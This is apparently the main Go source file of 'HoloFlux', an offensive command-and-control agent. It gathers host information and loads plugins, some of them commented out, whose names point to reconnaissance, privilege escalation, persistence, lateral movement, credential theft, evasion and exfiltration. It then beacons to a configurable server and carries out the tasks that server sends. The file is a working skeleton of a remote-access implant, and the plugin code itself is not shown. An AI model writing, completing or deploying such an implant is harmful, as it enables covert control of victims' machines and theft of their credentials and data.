package main

import (
	"fmt"
	"holoflux/core"
	"os"
	"time"

	// ── Import plugins here to include them in the build ──
	// Uncomment the plugins you need:
	//
	// _ "holoflux/plugins/recon"
	// _ "holoflux/plugins/privesc"
	// _ "holoflux/plugins/persist"
	// _ "holoflux/plugins/lateral"
	// _ "holoflux/plugins/creds"
	// _ "holoflux/plugins/evasion"
	// _ "holoflux/plugins/kernel"
	// _ "holoflux/plugins/exfil"
	// _ "holoflux/plugins/frenzy"
	//
	// ── Import transports ──
	// _ "holoflux/transport"
)

// Build-time variables (injected by -ldflags)
var (
	ServerAddr = "CHANGE_ME"
	AgentID    = ""
	BuildDate  = ""
)

func main() {
	// Collect system info
	sysinfo := core.CollectSysInfo()
	fmt.Fprintf(os.Stderr, "[*] HoloFlux agent starting on %s/%s\n", sysinfo.OS, sysinfo.Arch)

	// Profile environment
	profiler := core.NewProfiler()
	env, risk := profiler.Scan()
	_ = env
	_ = risk

	// Load platform-compatible plugins
	plugins := core.LoadPlugins()
	fmt.Fprintf(os.Stderr, "[*] Loaded %d plugins\n", len(plugins))

	// Initialize agent context
	ctx := &core.AgentContext{
		OS:       sysinfo.OS,
		Arch:     sysinfo.Arch,
		User:     sysinfo.User,
		Hostname: sysinfo.Hostname,
		PID:      sysinfo.PID,
		IsAdmin:  false, // plugin will detect
		Risk:     risk,
		Plugins:  make(map[string]core.Plugin),
		Engines:  make(map[string]core.Engine),
		Bridges:  make(map[string]core.Bridge),
	}

	// Init plugins
	for _, p := range plugins {
		if err := p.Init(ctx); err != nil {
			fmt.Fprintf(os.Stderr, "[!] Plugin %s init failed: %v\n", p.Name(), err)
			continue
		}
		ctx.Plugins[p.Name()] = p
	}

	// Select transport and start beacon
	transport, err := core.SelectTransport(ServerAddr)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] No transport available: %v\n", err)
		os.Exit(1)
	}

	// Generate key pair for encrypted comms
	kp, err := core.GenerateKeyPair()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] Key generation failed: %v\n", err)
		os.Exit(1)
	}
	_ = kp // TODO: key exchange with server

	// Start beacon loop
	cfg := core.DefaultBeaconConfig()
	beacon := core.NewBeacon(cfg, transport, make([]byte, 32), AgentID)
	beacon.Start()

	// Main task execution loop
	for {
		task, ok := beacon.NextTask()
		if !ok {
			time.Sleep(100 * time.Millisecond)
			continue
		}

		plugin, err := core.FindPlugin(task.Plugin, ctx)
		if err != nil {
			beacon.SubmitResult(core.Result{Error: err.Error()})
			continue
		}

		result, err := plugin.Execute(task.Args)
		if err != nil {
			beacon.SubmitResult(core.Result{Error: err.Error()})
			continue
		}
		beacon.SubmitResult(result)
	}
}
